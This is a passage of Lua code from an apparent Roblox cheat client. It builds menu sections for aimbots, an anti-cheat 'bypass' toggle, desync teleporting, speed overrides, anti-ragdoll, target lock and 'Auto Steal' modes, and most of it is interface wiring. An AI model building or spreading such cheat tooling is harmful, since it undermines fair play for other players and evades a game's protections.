    sidebarHandle.TextSize=7;sidebarHandle.TextXAlignment=Enum.TextXAlignment.Center
    sidebarHandle.TextTruncate=Enum.TextTruncate.AtEnd;sidebarHandle.ZIndex=9
    guiCorner(sidebarHandle,6)
    local sidebarBuyerStroke=guiStroke(sidebarHandle,Color3.fromRGB(115,118,132),1)
    sidebarBuyerStroke.Transparency=.2
    local sidebarHandleGrad=Instance.new("UIGradient",sidebarHandle)
    sidebarHandleGrad.Color=_gAccentGrad(0)
    task.spawn(function()
        while sidebarHandle and sidebarHandle.Parent do
            local now=tick()
            sidebarHandleGrad.Offset=Vector2.new(math.sin(now*.65)*.55,0)
            sidebarHandleGrad.Color=_gAccentGrad(now)
            task.wait(.04)
        end
    end)
    table.insert(_themeExtRefs,{callback=function(thm)
        pcall(function()
            sidebarCardStroke.Color=thm.accentDark
            sidebarAccent.BackgroundColor3=thm.accentDark
            sidebarAvatarRing.BackgroundColor3=thm.accentBg
            sidebarAvatarStroke.Color=thm.accentDark
        end)
    end})

    
    do
    local sp=CategoryRefs.contents["Speed"]
    do local b=mkSection(sp,"AUTO PATHS",0)
    local _,svAutoLeft=addToggleRow(b,"Auto Left",autoLeftEnabled,1,"autoLeft",function(on)
        if on and _GACC.safeBlocked() then task.defer(function() if autoLeftSetVisual then autoLeftSetVisual(false) end end);return end
        if on then
            if autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
            if autoBatEnabled then stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
            if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
            if batDesyncTpEnabled then batDesyncTpEnabled=false;stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end end
            autoLeftEnabled=true;startAutoLeft();if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(true) end
        else autoLeftEnabled=false;stopAutoLeft();if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
        saveConfig()
    end)
    autoLeftSetVisual=svAutoLeft
    local _,svAutoRight=addToggleRow(b,"Auto Right",autoRightEnabled,2,"autoRight",function(on)
        if on and _GACC.safeBlocked() then task.defer(function() if autoRightSetVisual then autoRightSetVisual(false) end end);return end
        if on then
            if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
            if autoBatEnabled then stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
            if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
            if batDesyncTpEnabled then batDesyncTpEnabled=false;stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end;if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(false) end end
            autoRightEnabled=true;startAutoRight();if mobBtnRefs.autoRight then mobBtnRefs.autoRight(true) end
        else autoRightEnabled=false;stopAutoRight();if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
        saveConfig()
    end)
    autoRightSetVisual=svAutoRight
    end

    do local b=mkSection(sp,"SPEED CONFIGURATION",1)
    addInputRow(b,"Normal Speed",NS,1,function(v) NS=v; saveConfig() end,function() return NS end,function(v) return v<=500 end)
    local carrySpeedInputBox
    local _,createdCarrySpeedInput=addInputRow(b,"Carry Speed",formatCarryDisplay(carryDisplayValue()),2,function(v)
        CS=carryInternalFromDisplay(v)
        if carrySpeedInputBox then carrySpeedInputBox.Text=tostring(formatCarryDisplay(carryDisplayValue())) end
        saveConfig()
    end,function() return formatCarryDisplay(carryDisplayValue()) end,function(v) return v<=500 end)
    carrySpeedInputBox=createdCarrySpeedInput
    _GACC.carrySpeedInputBox=carrySpeedInputBox
    addInputRow(b,"Lagger Normal Speed",LAGGER_SPEED,3,function(v)
        LAGGER_SPEED=math.clamp(v,1,500);saveConfig()
    end,function() return LAGGER_SPEED end,function(v) return v<=500 end)
    addInputRow(b,"Lagger Carry Speed",LAGGER_CARRY_SPEED,4,function(v)
        LAGGER_CARRY_SPEED=math.clamp(v,1,500);saveConfig()
    end,function() return LAGGER_CARRY_SPEED end,function(v) return v<=500 end)
    local _,safeCarryVisual=addToggleRow(b,"Carry Mode",carrySpeedActive,5,"carryMode",function(on)
        carrySpeedActive=on
        _GACC.manualCarryMode=on
        if on then laggerModeEnabled=false;laggerCarryActive=false end
        if _GACC.safeLaggerVisual then _GACC.safeLaggerVisual(laggerModeEnabled) end
        if _GACC.safeLaggerCarryVisual then _GACC.safeLaggerCarryVisual(laggerCarryActive) end
        if mobBtnRefs.carrySpeed then mobBtnRefs.carrySpeed(carrySpeedActive) end
        if refreshSpeedModeLabel then refreshSpeedModeLabel() end
        saveConfig()
    end)
    _GACC.safeCarryVisual=safeCarryVisual
    local _,safeLaggerVisual=addToggleRow(b,"Lagger Mode",laggerModeEnabled,6,"laggerToggle",function(on)
        laggerModeEnabled=on
        if on then carrySpeedActive=false;laggerCarryActive=false;_GACC.manualCarryMode=false end
        if _GACC.safeCarryVisual then _GACC.safeCarryVisual(carrySpeedActive) end
        if _GACC.safeLaggerCarryVisual then _GACC.safeLaggerCarryVisual(laggerCarryActive) end
        if refreshSpeedModeLabel then refreshSpeedModeLabel() end
        saveConfig()
    end)
    _GACC.safeLaggerVisual=safeLaggerVisual
    local _,safeLaggerCarryVisual=addToggleRow(b,"Lagger Carry",laggerCarryActive,7,nil,function(on)
        laggerCarryActive=on
        if on then carrySpeedActive=false;laggerModeEnabled=false;_GACC.manualCarryMode=false end
        if _GACC.safeCarryVisual then _GACC.safeCarryVisual(carrySpeedActive) end
        if _GACC.safeLaggerVisual then _GACC.safeLaggerVisual(laggerModeEnabled) end
        if refreshSpeedModeLabel then refreshSpeedModeLabel() end
        saveConfig()
    end)
    _GACC.safeLaggerCarryVisual=safeLaggerCarryVisual
    local _,autoCarryVisual=addToggleRow(b,"Auto Carry Speed",_GACC.autoCarrySpeedEnabled,8,nil,function(on)
        _GACC.autoCarrySpeedEnabled=on==true
        if not on and _GACC.disableAutoCarry then _GACC.disableAutoCarry() end
        saveConfig()
    end)
    _GACC.autoCarrySpeedVisual=autoCarryVisual
    end
    end 

    -- Anti Sammy-style tabs picker, matched to CodeX. Only navigation and
    -- content geometry change; the existing main header is never rebuilt.
    local layoutOverlay=Instance.new("Frame",GuiHub)
    layoutOverlay.Name="CodeXTabsLayout";layoutOverlay.Size=UDim2.fromScale(1,1)
    layoutOverlay.BackgroundColor3=Color3.new(0,0,0);layoutOverlay.BackgroundTransparency=.38
    layoutOverlay.BorderSizePixel=0;layoutOverlay.Visible=false;layoutOverlay.ZIndex=80
    local layoutPanel=Instance.new("Frame",layoutOverlay)
    layoutPanel.AnchorPoint=Vector2.new(.5,.5);layoutPanel.Position=UDim2.fromScale(.5,.5)
    layoutPanel.Size=UDim2.fromOffset(300,336);layoutPanel.BackgroundColor3=Color3.fromRGB(6,6,9)
    layoutPanel.BorderSizePixel=0;layoutPanel.ZIndex=81;guiCorner(layoutPanel,13)
    local layoutPanelStroke=guiStroke(layoutPanel,_ACC.accentDark,1.4)
    local layoutHeader=Instance.new("Frame",layoutPanel)
    layoutHeader.Size=UDim2.new(1,-4,0,48);layoutHeader.Position=UDim2.fromOffset(2,2)
    layoutHeader.BackgroundColor3=Color3.fromRGB(11,11,16);layoutHeader.BorderSizePixel=0
    layoutHeader.ZIndex=82;guiCorner(layoutHeader,11);makeDraggable_cyber(layoutHeader,layoutPanel)
    local layoutTitle=Instance.new("TextLabel",layoutHeader)
    layoutTitle.Size=UDim2.new(1,-52,0,20);layoutTitle.Position=UDim2.fromOffset(14,6)
    layoutTitle.BackgroundTransparency=1;layoutTitle.Text="TABS LAYOUT";layoutTitle.TextColor3=_ACC.accent
    layoutTitle.Font=Enum.Font.GothamBlack;layoutTitle.TextSize=12;layoutTitle.TextXAlignment=Enum.TextXAlignment.Left;layoutTitle.ZIndex=83
    local layoutSub=Instance.new("TextLabel",layoutHeader)
    layoutSub.Size=UDim2.new(1,-52,0,14);layoutSub.Position=UDim2.fromOffset(14,26)
    layoutSub.BackgroundTransparency=1;layoutSub.Text="Choose where the category tabs sit"
    layoutSub.TextColor3=Color3.fromRGB(125,128,145);layoutSub.Font=Enum.Font.Gotham
    layoutSub.TextSize=8;layoutSub.TextXAlignment=Enum.TextXAlignment.Left;layoutSub.ZIndex=83
    local layoutClose=Instance.new("TextButton",layoutHeader)
    layoutClose.Size=UDim2.fromOffset(28,26);layoutClose.Position=UDim2.new(1,-34,0,6)
    layoutClose.BackgroundColor3=_ACC.accentBg;layoutClose.BorderSizePixel=0;layoutClose.Text="×"
    layoutClose.TextColor3=_ACC.accent;layoutClose.Font=Enum.Font.GothamBlack;layoutClose.TextSize=17;layoutClose.ZIndex=84
    guiCorner(layoutClose,7);layoutClose.MouseButton1Click:Connect(function() layoutOverlay.Visible=false end)

    local layoutCards={}
    local function refreshLayoutCards()
        for name,ref in pairs(layoutCards) do
            local selected=tabsLayout==name
            ref.stroke.Color=selected and _ACC.accent or Color3.fromRGB(46,48,62)
            ref.stroke.Thickness=selected and 2 or 1;ref.stroke.Transparency=selected and .02 or .45
            ref.badge.Visible=selected;ref.preview.BackgroundColor3=selected and _ACC.accent or _ACC.accentDark
        end
    end
    local actionSectionRef=nil
    local mobileControlsSectionRef=nil
    local function placeActionSection()
        -- The old Actions controls now live at the bottom of Visuals. The
        -- internal "Actions" page is retained as the new Settings page so
        -- existing saved layouts and references remain compatible.
        local destination=CategoryRefs.contents["Visuals"]
        if not destination then return end
        if actionSectionRef and actionSectionRef.Parent~=destination then actionSectionRef.Parent=destination end
        if mobileControlsSectionRef and mobileControlsSectionRef.Parent~=destination then mobileControlsSectionRef.Parent=destination end
    end
    local function applyTabsLayout(style,skipSave)
        style="SIDEBAR"
        tabsLayout=style
        local scrolling=style=="SCROLLING";local horizontal=style=="TOP" or style=="BOTTOM"
        TabRail.Visible=not scrolling
        tabMetricsPanel.Visible=style=="SIDEBAR"
        sidebarPlayerCard.Visible=style=="SIDEBAR"
        -- Sidebar mode shows only the tab cards: no rail backing or divider.
        SidebarDiv.Visible=false
        TabRail.BackgroundTransparency=1
        railPadding.PaddingTop=UDim.new(0,style=="SIDEBAR" and 4 or 0)
        railPadding.PaddingBottom=UDim.new(0,style=="SIDEBAR" and 4 or 0)
        placeActionSection()
        if scrolling then
            CF.Position=UDim2.new(0,10,0,HEADER_H+5);CF.Size=UDim2.new(1,-20,1,-(HEADER_H+14))
            scrollTrack.Position=UDim2.new(1,-5,0,HEADER_H+9);scrollTrack.Size=UDim2.new(0,2,1,-(HEADER_H+22))
            for name,page in pairs(CategoryRefs.contents) do page.Visible=name~="Actions" end
        elseif style=="TOP" then
            TabRail.Position=UDim2.new(0,10,0,HEADER_H+6);TabRail.Size=UDim2.new(1,-20,0,40)
            CF.Position=UDim2.new(0,10,0,HEADER_H+52);CF.Size=UDim2.new(1,-20,1,-(HEADER_H+61))
            scrollTrack.Position=UDim2.new(1,-5,0,HEADER_H+56);scrollTrack.Size=UDim2.new(0,2,1,-(HEADER_H+69))
        elseif style=="SIDEBAR" then
            -- Drawing layout: all tabs down the right edge, live TIME/FPS/
            -- PING/REGION beneath them, and the player card at bottom-right.
            TabRail.Position=UDim2.new(1,-119,0,HEADER_H+5);TabRail.Size=UDim2.new(0,119,1,-(HEADER_H+68))
            SidebarDiv.Position=UDim2.new(1,-120,0,HEADER_H+5);SidebarDiv.Size=UDim2.new(0,1,1,-(HEADER_H+14))
            CF.Position=UDim2.new(0,10,0,HEADER_H+5);CF.Size=UDim2.new(1,-139,1,-(HEADER_H+33))
            scrollTrack.Position=UDim2.new(1,-124,0,HEADER_H+9);scrollTrack.Size=UDim2.new(0,2,1,-(HEADER_H+42))
        else
            TabRail.Position=UDim2.new(0,10,1,-48);TabRail.Size=UDim2.new(1,-20,0,40)
            CF.Position=UDim2.new(0,10,0,HEADER_H+5);CF.Size=UDim2.new(1,-20,1,-(HEADER_H+61))
            scrollTrack.Position=UDim2.new(1,-5,0,HEADER_H+9);scrollTrack.Size=UDim2.new(0,2,1,-(HEADER_H+69))
        end
        local railLayout=TabRail:FindFirstChildOfClass("UIListLayout")
        if railLayout then
            railLayout.FillDirection=horizontal and Enum.FillDirection.Horizontal or Enum.FillDirection.Vertical
            railLayout.HorizontalAlignment=Enum.HorizontalAlignment.Center
            railLayout.VerticalAlignment=horizontal and Enum.VerticalAlignment.Center or Enum.VerticalAlignment.Top
        end
        if not scrolling then
            for name,button in pairs(CategoryRefs.btns) do
                local row=button.Parent;local badge=row:FindFirstChild("Badge")
                local subLabel=nil
                for _,child in ipairs(row:GetChildren()) do if child:IsA("TextLabel") then subLabel=child end end
                row.Size=horizontal and UDim2.new(1/#Categories,-5,0,32)
                    or UDim2.new(1,-12,0,DEVICE_IS_MOBILE and 43 or 48)
                if badge then badge.Visible=not horizontal end;if subLabel then subLabel.Visible=not horizontal end
                button.Position=horizontal and UDim2.fromOffset(4,4) or UDim2.new(0,45,0,6)
                button.Size=horizontal and UDim2.new(1,-8,1,-8) or UDim2.new(1,-45,0,22)
                button.TextXAlignment=horizontal and Enum.TextXAlignment.Center or Enum.TextXAlignment.Left
                local indicator=row:FindFirstChild("indicator")
                if indicator then
                    if horizontal then
                        indicator.AnchorPoint=Vector2.new(.5,1);indicator.Position=UDim2.new(.5,0,1,-1)
                        indicator.Size=name==CategoryRefs.active and UDim2.new(.65,0,0,2) or UDim2.new(.25,0,0,2)
                    else
                        indicator.AnchorPoint=Vector2.new(0,.5);indicator.Position=UDim2.new(0,0,.5,0)
                        indicator.Size=name==CategoryRefs.active and UDim2.new(0,3,0,28) or UDim2.new(0,3,0,14)
                    end
                end
                CategoryRefs.contents[name].Visible=name==CategoryRefs.active
            end
        end
        CF.CanvasPosition=Vector2.zero;refreshContentCanvas();refreshLayoutCards()
        if not skipSave then saveConfig() end
    end
    _GACC.applyTabsLayout=applyTabsLayout
    local layoutDefs={{"SCROLLING","Default","Original scrolling layout"},{"TOP","Top Bar","Tabs across the top"},{"SIDEBAR","Sidebar","Vertical tabs on the left"},{"BOTTOM","Bottom Bar","Tabs along the bottom"}}
    for index,definition in ipairs(layoutDefs) do
        local key,title,desc=definition[1],definition[2],definition[3]
        local card=Instance.new("TextButton",layoutPanel)
        card.Size=UDim2.new(1,-20,0,56);card.Position=UDim2.fromOffset(10,58+(index-1)*64)
        card.BackgroundColor3=Color3.fromRGB(11,11,17);card.BackgroundTransparency=.08
        card.BorderSizePixel=0;card.Text="";card.AutoButtonColor=false;card.ZIndex=82;guiCorner(card,10)
        local cardStroke=guiStroke(card,Color3.fromRGB(46,48,62),1);cardStroke.Transparency=.45
        local box=Instance.new("Frame",card);box.Size=UDim2.fromOffset(62,40);box.Position=UDim2.fromOffset(9,8)
        box.BackgroundColor3=Color3.fromRGB(5,5,8);box.BorderSizePixel=0;box.ZIndex=83;guiCorner(box,6)
        local preview=Instance.new("Frame",box);preview.BackgroundColor3=_ACC.accentDark;preview.BorderSizePixel=0;preview.ZIndex=84;guiCorner(preview,2)
        if key=="SCROLLING" then preview.Size=UDim2.new(.72,0,.62,0);preview.Position=UDim2.new(.14,0,.19,0)
        elseif key=="TOP" then preview.Size=UDim2.new(.72,0,0,4);preview.Position=UDim2.new(.14,0,0,7)
        elseif key=="SIDEBAR" then preview.Size=UDim2.new(0,5,.62,0);preview.Position=UDim2.new(0,5,.25,0)
        else preview.Size=UDim2.new(.72,0,0,4);preview.Position=UDim2.new(.14,0,1,-7) end
        local titleLabel=Instance.new("TextLabel",card);titleLabel.Size=UDim2.new(1,-105,0,18);titleLabel.Position=UDim2.fromOffset(84,10)
        titleLabel.BackgroundTransparency=1;titleLabel.Text=title;titleLabel.TextColor3=Color3.fromRGB(232,235,246)
        titleLabel.Font=Enum.Font.GothamBlack;titleLabel.TextSize=11;titleLabel.TextXAlignment=Enum.TextXAlignment.Left;titleLabel.ZIndex=83
        local descLabel=Instance.new("TextLabel",card);descLabel.Size=UDim2.new(1,-105,0,15);descLabel.Position=UDim2.fromOffset(84,29)
        descLabel.BackgroundTransparency=1;descLabel.Text=desc;descLabel.TextColor3=Color3.fromRGB(120,123,140)
        descLabel.Font=Enum.Font.Gotham;descLabel.TextSize=8;descLabel.TextXAlignment=Enum.TextXAlignment.Left;descLabel.ZIndex=83
        local badge=Instance.new("TextLabel",card);badge.Size=UDim2.fromOffset(22,14);badge.Position=UDim2.new(1,-30,.5,-7)
        badge.BackgroundColor3=_ACC.accentBg;badge.BorderSizePixel=0;badge.Text="ON";badge.TextColor3=_ACC.accent
        badge.Font=Enum.Font.GothamBlack;badge.TextSize=7;badge.ZIndex=84;guiCorner(badge,5)
        layoutCards[key]={stroke=cardStroke,badge=badge,preview=preview}
        card.MouseEnter:Connect(function() tw(card,{BackgroundColor3=_ACC.accentRowHover}) end)
        card.MouseLeave:Connect(function() tw(card,{BackgroundColor3=Color3.fromRGB(11,11,17)}) end)
        card.MouseButton1Click:Connect(function() applyTabsLayout(key,false);layoutOverlay.Visible=false end)
    end
    table.insert(_themeExtRefs,{callback=function(thm) pcall(function()
        layoutPanelStroke.Color=thm.accentDark;layoutTitle.TextColor3=thm.accent
        layoutClose.BackgroundColor3=thm.accentBg;layoutClose.TextColor3=thm.accent
        for _,ref in pairs(layoutCards) do ref.badge.BackgroundColor3=thm.accentBg;ref.badge.TextColor3=thm.accent end
        refreshLayoutCards()
    end) end})
    local function openTabsLayout()
        refreshLayoutCards();layoutOverlay.Visible=true
        layoutPanel.Size=UDim2.fromOffset(276,310)
        tw(layoutPanel,{Size=UDim2.fromOffset(300,336)},TweenInfo.new(.2,Enum.EasingStyle.Back,Enum.EasingDirection.Out))
    end
    applyTabsLayout(tabsLayout,true)

    
    task.spawn(function()

    do
    local cp=CategoryRefs.contents["Combat"]
    local misc=CategoryRefs.contents["Movement"]
    do local b=mkSection(cp,"BAT CONTROLS",0)
    local _,svAutoBat=addToggleRow(b,"Bat Aimbot",autoBatEnabled,1,"circle",function(on)
        if on and _GACC.safeBlocked() then task.defer(function() if autoBatSetVisual then autoBatSetVisual(false) end end);return end
        if on then
            if aimbotV2Enabled and stopAimbotV2 then
                stopAimbotV2()
                aimbotV2Enabled=false
                if aimbotV2SetVisual then aimbotV2SetVisual(false) end
            end
            if batDesyncTpEnabled then batDesyncTpEnabled=false;stopBatDesyncTp();if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end end
            if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
            if autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
            queueAutoBatStart();if mobBtnRefs.autoBat then mobBtnRefs.autoBat(true) end
        else stopBatAimbot();if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
        saveConfig()
    end)
    autoBatSetVisual=svAutoBat
    addInputRow(b,"Bat Aimbot Speed",autoBatSpeed,2,function(value)
        autoBatSpeed=math.clamp(tonumber(value) or autoBatSpeed,1,250)
        saveConfig()
    end)
    local _,svAimbotV2=addToggleRow(b,"Aimbot V2 [ Bypass Anti Bat ]",aimbotV2Enabled,3,nil,function(on)
        aimbotV2Enabled=on==true
        if aimbotV2Enabled and _GACC.safeBlocked() then
            aimbotV2Enabled=false
            if aimbotV2SetVisual then aimbotV2SetVisual(false) end
            saveConfig()
            return
        end
        if aimbotV2Enabled then
            if not startAimbotV2() then
                aimbotV2Enabled=false
                if aimbotV2SetVisual then aimbotV2SetVisual(false) end
            end
        elseif stopAimbotV2 then
            stopAimbotV2()
        end
        if aimbotV2SetVisual then aimbotV2SetVisual(aimbotV2Enabled) end
        saveConfig()
    end)
    aimbotV2SetVisual=svAimbotV2
    addInputRow(b,"Aimbot V2 Speed",aimbotV2Speed,4,function(value)
        aimbotV2Speed=math.clamp(tonumber(value) or aimbotV2Speed,1,250)
        saveConfig()
    end)
    local _,svMirrorTpDown=addToggleRow(b,"Mirror Tp down",mirrorTpDownEnabled,5,nil,function(on)
        mirrorTpDownEnabled=on==true
        if mirrorTpDownEnabled then
            if startMirrorTpDown then startMirrorTpDown() end
        elseif stopMirrorTpDown then
            stopMirrorTpDown()
        end
        if mirrorTpDownSetVisual then mirrorTpDownSetVisual(mirrorTpDownEnabled) end
        saveConfig()
    end)
    mirrorTpDownSetVisual=svMirrorTpDown
    local _,svBatDesyncTp=addToggleRow(b,"Bat Desync TP",batDesyncTpEnabled,6,"batDesyncTp",function(on)
        if on and _GACC.safeBlocked() then task.defer(function() if batDesyncTpSetVisual then batDesyncTpSetVisual(false) end end);return end
        if on then
            if autoBatEnabled then autoBatEnabled=false;stopBatAimbot();if autoBatSetVisual then autoBatSetVisual(false) end;if mobBtnRefs.autoBat then mobBtnRefs.autoBat(false) end end
            if aimbotV2Enabled and stopAimbotV2 then aimbotV2Enabled=false;stopAimbotV2();if aimbotV2SetVisual then aimbotV2SetVisual(false) end end
            if autoLeftEnabled then autoLeftEnabled=false;stopAutoLeft();if autoLeftSetVisual then autoLeftSetVisual(false) end;if mobBtnRefs.autoLeft then mobBtnRefs.autoLeft(false) end end
            if autoRightEnabled then autoRightEnabled=false;stopAutoRight();if autoRightSetVisual then autoRightSetVisual(false) end;if mobBtnRefs.autoRight then mobBtnRefs.autoRight(false) end end
            startBatDesyncTp()
        else
            stopBatDesyncTp()
        end
        if mobBtnRefs.batDesyncTp then mobBtnRefs.batDesyncTp(batDesyncTpEnabled) end
        saveConfig()
    end)
    batDesyncTpSetVisual=svBatDesyncTp
    addToggleRow(b,"Auto Swing",autoSwingEnabled,7,nil,function(on) autoSwingEnabled=on;saveConfig(); end)
    addToggleRow(b,"Bat Counter",batCounterEnabled,8,nil,function(on) batCounterEnabled=on;if on then startBatCounter() else stopBatCounter() end;saveConfig() end)
    setBatCounterVisual = function(on) end
    end

    do local b=mkSection(misc,"RAGDOLL",0)
    local _,svRagdoll=addToggleRow(b,"Anti Ragdoll",antiRagdollEnabled,1,nil,function(on) antiRagdollEnabled=on;if on then startAntiRagdoll() else stopAntiRagdoll() end;saveConfig() end)
    setAntiRagVisual=svRagdoll
    if antiRagdollEnabled then svRagdoll(true) end
    _GACC.extras.addDropdownRow(b,"Ragdoll Mode",{"Splat","No Splat"},antiRagdollMode,2,function(mode)
        antiRagdollMode=mode=="No Splat" and "No Splat" or "Splat"
        ragdollMovementLockUntil=0
        saveConfig()
    end,60)
    addToggleRow(b,"Anti E01",antiE01Enabled,3,nil,function(on) if on then startAntiE01() else stopAntiE01() end;saveConfig() end)
    local _,svMedusa=addToggleRow(b,"Medusa Counter",medusaCounterEnabled,4,nil,function(on) medusaCounterEnabled=on;if on then setupMedusa(LP.Character) else stopMedusaCounter() end;saveConfig() end)
    setMedusaVisual=svMedusa
    local _,svUnwalk=addToggleRow(b,"Unwalk",unwalkEnabled,5,nil,function(on) unwalkEnabled=on;if on then startUnwalk() else stopUnwalk() end;saveConfig() end)
    setUnwalkVisual=svUnwalk
    addToggleRow(b,"Auto Reset on Death",_GACC.extras.getAutoReset(),6,nil,function(on) _GACC.extras.setAutoResetState(on); _GACC.extras.setupAutoReset(); saveConfig() end)
    end

    do local b=mkSection(misc,"TARGET LOCK",1)
    local _,setBodyLock=addToggleRow(b,"Body Lock",_GACC.extras.getBodyLock(),1,nil,function(on)
        if on then _GACC.extras.startBodyLock() else _GACC.extras.stopBodyLock() end; saveConfig()
    end)
    _GACC.extras.bodyLockSetVisual=setBodyLock
    addInputRow(b,"Lock Radius",_GACC.extras.getBodyLockRadius(),2,function(v) _GACC.extras.setBodyLockRadius(v); saveConfig() end)
    addToggleRow(b,"No Cam Collision",noCamCollisionEnabled,3,nil,function(on)
        if on then enableNoCamCollision() else disableNoCamCollision() end
        saveConfig()
    end)
    end

    do local b=mkSection(cp,"STEAL",3)
    local stealSettingRows={normal={},op={},semiInsta={}}
    local function syncStealSettingRows(animate)
        -- Each mode exposes only its own settings.  Semi Insta has the
        -- source file's preset selector plus its own radius.
        for mode,rows in pairs(stealSettingRows) do
            local show=mode==stealMode
            for _,settingRow in pairs(rows) do
                if settingRow then
                    if show then
                        settingRow.Visible=true
                        if animate then
                            settingRow.Size=UDim2.new(1,0,0,0)
                            tw(settingRow,{Size=UDim2.new(1,0,0,42)},TweenInfo.new(0.22,Enum.EasingStyle.Quint,Enum.EasingDirection.Out))
                        else
                            settingRow.Size=UDim2.new(1,0,0,42)
                        end
                    elseif animate then
                        tw(settingRow,{Size=UDim2.new(1,0,0,0)},TweenInfo.new(0.16,Enum.EasingStyle.Quint,Enum.EasingDirection.In))
                        task.delay(0.17,function() if settingRow and stealMode~=mode then settingRow.Visible=false end end)
                    else
                        settingRow.Visible=false
                    end
                end
            end
        end
    end

    
    do
        local Row=Instance.new("Frame",b)
        Row.Size=UDim2.new(1,0,0,42); Row.BackgroundColor3=Color3.fromRGB(11,11,17)
        Row.BackgroundTransparency=0.25; Row.BorderSizePixel=0; Row.LayoutOrder=1
        guiCorner(Row,6); local autoStealStroke=addSlotOutline(Row)
        local topGlow=Instance.new("Frame",Row)
        topGlow.Size=UDim2.new(1,-24,0,1); topGlow.Position=UDim2.new(0,12,0,0)
        topGlow.BackgroundColor3=_ACC.accent; topGlow.BackgroundTransparency=1; topGlow.BorderSizePixel=0; topGlow.Visible=false
        local topGlowGrad=Instance.new("UIGradient",topGlow)
        topGlowGrad.Transparency=NumberSequence.new({NumberSequenceKeypoint.new(0,1),NumberSequenceKeypoint.new(0.5,0),NumberSequenceKeypoint.new(1,1)})
        task.spawn(function()
            local x=-1
            while topGlow and topGlow.Parent do
                x=x+0.008; if x>1 then x=-1 end
                topGlowGrad.Offset=Vector2.new(x,0)
                task.wait(0.025)
            end
        end)

        
        local Lb=Instance.new("TextLabel",Row)
        Lb.Size=UDim2.new(0,90,0,18); Lb.Position=UDim2.new(0,14,0,12)
        Lb.BackgroundTransparency=1; Lb.Text="Auto Steal"
        Lb.TextColor3=Color3.fromRGB(210,210,225); Lb.TextSize=12; Lb.Font=Enum.Font.GothamBold
        Lb.TextXAlignment=Enum.TextXAlignment.Left
        local stealDesc=Instance.new("TextLabel",Row)
        stealDesc.Size=UDim2.new(1,-112,0,13); stealDesc.Position=UDim2.new(0,55,0,28)
        stealDesc.BackgroundTransparency=1; stealDesc.Text=""; stealDesc.Visible=false
        stealDesc.TextColor3=Color3.fromRGB(102,105,124); stealDesc.TextSize=8; stealDesc.Font=Enum.Font.Gotham
        stealDesc.TextXAlignment=Enum.TextXAlignment.Left

        
        
        local modeBtn=Instance.new("TextButton",Row)
        modeBtn.Size=UDim2.new(0,58,0,20); modeBtn.Position=UDim2.new(0,102,0,11)
        modeBtn.BackgroundColor3=Color3.fromRGB(28,28,34); modeBtn.BackgroundTransparency=0.1
        modeBtn.BorderSizePixel=0; modeBtn.ZIndex=6
        modeBtn.Font=Enum.Font.GothamBold; modeBtn.TextSize=8
        modeBtn.TextColor3=Color3.fromRGB(160,160,170)
        guiCorner(modeBtn,7)
        local modeBtnStroke=guiStroke(modeBtn,Color3.fromRGB(55,55,65),1)

        local function updateModeBtn()
            if stealMode=="op" then
                modeBtn.Text="SEMI"
                tw(modeBtn,{BackgroundColor3=_ACC.accentBg,BackgroundTransparency=0.05})
                modeBtn.TextColor3=_ACC.accent
                if modeBtnStroke then modeBtnStroke.Color=_ACC.accentDark end
            elseif stealMode=="semiInsta" then
                modeBtn.Text="SEMI INSTA"
                tw(modeBtn,{BackgroundColor3=_ACC.accentBg,BackgroundTransparency=0.05})
                modeBtn.TextColor3=_ACC.accent
                if modeBtnStroke then modeBtnStroke.Color=_ACC.accentDark end
            else
                modeBtn.Text="NORMAL"
                tw(modeBtn,{BackgroundColor3=Color3.fromRGB(28,28,34),BackgroundTransparency=0.1})
                modeBtn.TextColor3=Color3.fromRGB(160,160,170)
                if modeBtnStroke then modeBtnStroke.Color=Color3.fromRGB(55,55,65) end
            end
        end
        updateModeBtn()

        modeBtn.MouseEnter:Connect(function() tw(modeBtn,{BackgroundTransparency=0}) end)
        modeBtn.MouseLeave:Connect(function() updateModeBtn() end)

        local arrowBtn=Instance.new("TextButton",Row)
        arrowBtn.Size=UDim2.new(0,22,0,20); arrowBtn.Position=UDim2.new(0,166,0,11)
        arrowBtn.BackgroundColor3=Color3.fromRGB(28,28,34); arrowBtn.BackgroundTransparency=0.1
        arrowBtn.BorderSizePixel=0; arrowBtn.Text="v"; arrowBtn.TextColor3=_ACC.accent
        arrowBtn.Font=Enum.Font.GothamBold; arrowBtn.TextSize=10; arrowBtn.ZIndex=8
        guiCorner(arrowBtn,7); local arrowStroke=guiStroke(arrowBtn,Color3.fromRGB(55,55,65),1)

        local modeDrop=Instance.new("Frame",Row)
        modeDrop.Size=UDim2.new(1,-24,0,0); modeDrop.Position=UDim2.new(0,12,0,44)
        modeDrop.BackgroundColor3=Color3.fromRGB(7,7,12); modeDrop.BackgroundTransparency=0.04
        modeDrop.BorderSizePixel=0; modeDrop.ClipsDescendants=true; modeDrop.ZIndex=7
